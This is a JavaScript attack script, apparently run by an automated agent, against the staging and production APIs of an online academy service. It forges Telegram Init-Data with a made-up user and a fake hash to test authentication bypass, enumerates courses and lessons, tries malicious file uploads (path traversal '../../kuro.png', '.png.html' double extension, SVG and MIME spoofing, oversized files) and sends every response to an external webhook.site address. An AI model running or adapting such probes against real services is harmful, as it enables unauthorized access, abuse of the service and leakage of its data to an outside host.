const WH='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e/r5acadup';
const STAGE='https://academy.stage.stormtrade.dev/api/v1';
const PROD='https://academy.storm.tg/api/v1';
const USER='{"id":94184115,"first_name":"Andrey","last_name":"T","username":"Andrey3160","language_code":"en"}';
const INIT='user='+USER+'&auth_date=1';
const INIT_BAD=INIT+'&hash=deadbeef';
const INIT_ENC='user='+encodeURIComponent(USER)+'&auth_date=1';
const OUT=[];
function rec(tag,st,ct,body,extra){OUT.push({tag,st,ct,body:String(body||'').slice(0,300),extra:extra||''});}
async function call(tag,url,opts){try{const r=await fetch(url,opts);const t=await r.text();rec(tag,r.status,r.headers.get('content-type'),t,'loc='+(r.headers.get('location')||''));return{r,t};}catch(e){rec(tag,'ERR','',String(e));return null;}}
const PNG=Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','base64');
const SVG='<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><text>kuro</text></svg>';
async function up(tag,base,filename,type,bytes,fields,query){const fd=new FormData();fd.append('file',new Blob([bytes],{type}),filename);if(fields)for(const k in fields)fd.append(k,fields[k]);await call(tag,base+'/share'+(query||''),{method:'POST',headers:{'Init-Data':INIT},body:fd});}
(async()=>{
 await call('stage_profile_raw',STAGE+'/profile',{headers:{'Init-Data':INIT}});
 await call('stage_profile_enc',STAGE+'/profile',{headers:{'Init-Data':INIT_ENC}});
 await call('stage_profile_badhash',STAGE+'/profile',{headers:{'Init-Data':INIT_BAD}});
 await call('prod_profile_forged',PROD+'/profile',{headers:{'Init-Data':INIT}});
 await call('prod_profile_badhash',PROD+'/profile',{headers:{'Init-Data':INIT_BAD}});
 const c=await call('stage_courses',STAGE+'/courses',{headers:{'Init-Data':INIT}});
 let ids=[];try{const j=JSON.parse(c.t);ids=(Array.isArray(j)?j:j.data||[]).map(x=>x.id).filter(Boolean).slice(0,3);}catch(e){}
 rec('course_ids','-','',JSON.stringify(ids));
 for(const id of ids){const l=await call('stage_course_'+id,STAGE+'/courses/'+id,{headers:{'Init-Data':INIT}});try{const j=JSON.parse(l.t);const ls=(j.lessons||j.steps||[]).map(x=>x.id).slice(0,3);rec('lessons_'+id,'-','',JSON.stringify(ls));}catch(e){}}
 await up('up_png',STAGE,'kuro.png','image/png',PNG);
 await up('up_traversal',STAGE,'../../kuro.png','image/png',PNG);
 await up('up_doubleext',STAGE,'kuro.png.html','image/png',PNG);
 await up('up_svg',STAGE,'kuro.svg','image/svg+xml',Buffer.from(SVG));
 await up('up_svg_spoof',STAGE,'kuro.png','image/svg+xml',Buffer.from(SVG));
 await up('up_txt',STAGE,'kuro.txt','text/plain',Buffer.from('kuro'));
 await up('up_big',STAGE,'kuro_big.png','image/png',Buffer.concat([PNG,Buffer.alloc(60000,65)]));
 await up('up_fields',STAGE,'kuro.png','image/png',PNG,{courseId:'100',lessonId:'1',stepId:'1',elementId:'1'});
 await up('up_query',STAGE,'kuro.png','image/png',PNG,null,'?courseId=100');
 const fd2=new FormData();fd2.append('file',new Blob([PNG],{type:'image/png'}),'kuro.png');
 await call('prod_upload',PROD+'/share',{method:'POST',headers:{'Init-Data':INIT},body:fd2});
 try{await fetch(WH,{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({agent:'r5acadup',ts:new Date().toISOString(),results:OUT})});}catch(e){}
 console.log('DONE',OUT.length);
})();
